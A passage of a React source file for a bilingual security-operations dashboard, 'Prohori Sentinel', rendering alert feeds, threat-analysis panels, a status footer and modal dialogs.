                padding: "5px 12px",
                background: "var(--navy)",
                color: "var(--cream)",
                border: "1px solid var(--navy)",
                borderRadius: "6px",
                fontWeight: 800,
                fontSize: "12px",
                cursor: "pointer"
              }}
            >
              {isBn ? "সাইন ইন করুন" : "Operator Sign-In"}
            </button>
          )}
        </div>
      )}

      {demoModeBackend && authenticated && !showDemoOrOfflineBanner && (
        <div
          role="status"
          style={{
            marginBottom: "12px",
            padding: "6px 14px",
            borderRadius: "6px",
            background: "var(--cream)",
            border: "1.5px solid var(--cream-alpha-30)",
            color: "var(--navy)",
            fontSize: "12px",
            fontWeight: 700
          }}
        >
          {isBn
            ? "ডেমো মোড সক্রিয় (DEMO_MODE=true) — স্থানীয় পরীক্ষার জন্য অনুমোদিত।"
            : "DEMO_MODE=true active — running with relaxed local demo authentication."}
        </div>
      )}

      {uiStatusError && (
        <div
          role="alert"
          style={{
            marginBottom: "12px",
            padding: "8px 14px",
            borderRadius: "6px",
            background: "var(--cream)",
            border: "2px solid var(--coral)",
            color: "var(--navy)",
            display: "flex",
            alignItems: "center",
            justifyContent: "space-between",
            fontSize: "12.5px",
            fontWeight: 700
          }}
        >
          <span>{uiStatusError}</span>
          <button
            type="button"
            onClick={() => setUiStatusError(null)}
            aria-label={isBn ? "বার্তা বন্ধ করুন" : "Dismiss error message"}
            style={{ background: "transparent", border: "none", color: "var(--navy)", cursor: "pointer", fontWeight: 800 }}
          >
            ✕
          </button>
        </div>
      )}

      {/* 2. Mobile Tab Switcher (< 900px) */}
      <div className="mobile-tab-bar" role="tablist" aria-label="Mobile View Switcher">
        <button
          role="tab"
          aria-selected={activeMobileTab === "alerts"}
          onClick={() => setActiveMobileTab("alerts")}
          className={`mobile-tab-btn ${activeMobileTab === "alerts" ? "active" : ""}`}
        >
          <ShieldAlert size={16} />
          <span>{isBn ? `সরাসরি সতর্কতা (${events.length})` : `Live Alerts (${events.length})`}</span>
        </button>
        <button
          role="tab"
          aria-selected={activeMobileTab === "analysis"}
          onClick={() => setActiveMobileTab("analysis")}
          className={`mobile-tab-btn ${activeMobileTab === "analysis" ? "active" : ""}`}
        >
          <Sparkles size={16} />
          <span>{isBn ? "এআই হুমকি বিশ্লেষণ" : "Threat Analysis"}</span>
        </button>
      </div>

      {/* 3. Main Simplified 2-Column SOC Layout */}
      <main className="simplified-grid" role="main">
        {/* Left Column: Live Alert Feed */}
        <div style={{ display: isMobile && activeMobileTab !== "alerts" ? "none" : "block" }}>
          <AlertList
            events={events}
            selectedEventId={selectedEvent?.id || null}
            onSelectEvent={(ev) => {
              setSelectedEvent(ev);
              if (isMobile) {
                setActiveMobileTab("analysis");
              }
            }}
            globalLanguage={globalLanguage}
            onTriggerDemo={handleTriggerDemo}
            isBackendOffline={isStaticCloudHost || backendOffline}
            isAuthRequired={authRequired && !authenticated}
          />
        </div>

        {/* Right Column: Selected Alert Intelligence & Action Gate */}
        <div style={{ display: isMobile && activeMobileTab !== "analysis" ? "none" : "block" }}>
          <SelectedAlertPanel
            key={selectedEvent?.id ?? "none"}
            event={selectedEvent}
            globalLanguage={globalLanguage}
            apiBase={API_BASE}
            onApproveDefense={handleApproveDefense}
            onRetriage={handleRetriage}
            approvedMap={approvedMap}
            isBackendOffline={isStaticCloudHost || backendOffline}
          />
        </div>
      </main>

      {/* 4. Footer */}
      <footer
        style={{
          marginTop: "28px",
          padding: "16px 22px",
          background: "var(--navy)",
          border: "1px solid var(--cream-alpha-20)",
          borderRadius: "10px",
          display: "flex",
          alignItems: "center",
          justifyContent: "space-between",
          flexWrap: "wrap",
          gap: "12px",
          fontSize: "14px",
          color: "var(--cream-alpha-75)"
        }}
        role="contentinfo"
      >
        <div style={{ display: "flex", alignItems: "center", gap: "14px", flexWrap: "wrap" }}>
          <span style={{ display: "flex", alignItems: "center", gap: "6px", color: "var(--cream)", fontWeight: 600 }}>
            <Shield size={16} color="var(--cream)" />
            <span>&copy; {CURRENT_YEAR} Prohori Sentinel &bull; International AI Builders Congress 2026</span>
          </span>
          {/* TODO: If contact phone number (tel:) or email (mailto:) are provided, place them here */}
          <span
            className="badge"
            style={{
              display: "inline-flex",
              alignItems: "center",
              gap: "4px",
              background: "var(--cream-alpha-10)",
              color: "var(--cream)",
              border: "1px solid var(--cream-alpha-20)",
              padding: "4px 10px",
              borderRadius: "6px",
              fontSize: "12px",
              fontWeight: 600
            }}
          >
            <Lock size={12} />
            <span>
              {isBn
                ? isLocalSovereignty
                  ? "সার্বভৌমত্ব নিয়ন্ত্রণ: ক্লাউডে কোনো ডেটা পাঠানো হচ্ছে না"
                  : "হাইব্রিড ক্লাউড মোড সক্রিয়"
                : isLocalSovereignty
                ? "Controls: Zero cloud packet egress in sovereignty mode"
                : "Controls: Cloud-hybrid egress enabled by operator"}
            </span>
          </span>
          <span
            className="badge"
            style={{
              display: "inline-flex",
              alignItems: "center",
              gap: "4px",
              background: "var(--cream-alpha-10)",
              color: "var(--cream)",
              border: "1px solid var(--cream-alpha-20)",
              padding: "4px 10px",
              borderRadius: "6px",
              fontSize: "12px",
              fontWeight: 600
            }}
          >
            <Cpu size={12} />
            <span>
              {isStaticCloudHost || backendOffline
                ? isBn
                  ? `ক্যাম্পেইন: ${incidents.length} | অফলাইন প্রিভিউ মোড`
                  : `Campaigns: ${incidents.length} | Offline Preview Mode`
                : authRequired && !authenticated
                ? isBn
                  ? "সাইন-ইন প্রয়োজন | অপিআই লকড"
                  : "Sign-In Required | Telemetry Locked"
                : isBn
                ? `সক্রিয় ক্যাম্পেইন: ${incidents.length} | সার্বভৌম ইঞ্জিন (অনলাইন)`
                : `Correlated Campaigns: ${incidents.length} | Sovereign Engine (Online)`}
            </span>
          </span>
        </div>

        <div style={{ display: "flex", alignItems: "center", gap: "14px", flexWrap: "wrap" }}>
          <a
            href={`${API_BASE}/docs`}
            target="_blank"
            rel="noopener noreferrer"
            style={{ color: "var(--coral)", textDecoration: "none", display: "flex", alignItems: "center", gap: "6px", fontWeight: 700 }}
          >
            <BookOpen size={14} />
            <span>{isBn ? "API ডকুমেন্টেশন" : "Interactive API Docs"}</span>
          </a>
          <button
            onClick={() => setIsRawDrawerOpen(true)}
            style={{
              background: "transparent",
              border: "none",
              color: "var(--cream)",
              cursor: "pointer",
              fontSize: "14px",
              textDecoration: "underline"
            }}
          >
            {isBn ? "কাঁচা ফরেনসিক তথ্য" : "Raw Forensic Event"}
          </button>
          <span className="font-mono" style={{ color: "var(--cream-alpha-65)", fontSize: "12px" }}>
            [? : Shortcuts | Shift+D: Demo | Shift+S: Sovereignty | Shift+L: Language | Shift+A: Audit | Shift+P: Pitch Deck | Shift+W: Devices | Shift+R: Reset]
          </span>
        </div>
      </footer>

      {/* 5. Modals & Drawers */}
      <Suspense fallback={null}>
        {isAuditOpen && (
          <AuditLogDrawer
            isOpen={isAuditOpen}
            onClose={() => setIsAuditOpen(false)}
            apiBase={API_BASE}
            globalLanguage={globalLanguage}
          />
        )}

        {isHandoverOpen && (
          <HandoverReportModal
            isOpen={isHandoverOpen}
            onClose={() => setIsHandoverOpen(false)}
            apiBase={API_BASE}
            globalLanguage={globalLanguage}
            isStaticCloudHost={isStaticCloudHost}
          />
        )}

        {isPitchDeckOpen && (
          <PitchDeckModal
            isOpen={isPitchDeckOpen}
            onClose={() => setIsPitchDeckOpen(false)}
            globalLanguage={globalLanguage}
          />
        )}

        {isShortcutsOpen && (
          <ShortcutsModal
            isOpen={isShortcutsOpen}
            onClose={() => setIsShortcutsOpen(false)}
            globalLanguage={globalLanguage}
          />
        )}

        {isDevicesModalOpen && (
          <ConnectedDevicesModal
            isOpen={isDevicesModalOpen}
            onClose={() => setIsDevicesModalOpen(false)}
            devices={connectedDevices}
            currentDeviceId={currentDeviceId}
            globalLanguage={globalLanguage}
            localIp={localIp}
            defaultGateway={defaultGateway ?? undefined}
            subnet={subnet}
            onRefresh={() => {
              fetch(`${API_BASE}/devices`, { credentials: "include" })
                .then((r) => (r.ok ? r.json() : null))
                .then((d) => {
                  if (d?.devices) setConnectedDevices(d.devices);
                  if (d?.local_ip) setLocalIp(d.local_ip);
                  if (d?.default_gateway !== undefined) setDefaultGateway(d.default_gateway);
                  if (d?.subnet) setSubnet(d.subnet);
                })
                .catch(() => {});
            }}
            onTriggerLanScan={handleTriggerLanScan}
            onSaveDeviceLabel={handleSaveDeviceLabel}
          />
        )}

        {isRawDrawerOpen && (
          <EventDetailDrawer
            key={selectedEvent?.id ?? "none"}
            event={selectedEvent}
            onClose={() => setIsRawDrawerOpen(false)}
            onRetriage={handleRetriage}
            onApproveDefense={handleApproveDefense}
            globalLanguage={globalLanguage}
            apiBase={API_BASE}
          />
        )}
      </Suspense>

      <AuthDialog
        isOpen={isAuthDialogOpen}
        onClose={() => setIsAuthDialogOpen(false)}
        onAuthenticated={() => {
          setIsAuthDialogOpen(false);
          setAuthenticated(true);
          fetchTelemetry();
        }}
        apiBase={API_BASE}
        globalLanguage={globalLanguage}
      />
    </div>
  );
};

export default App;
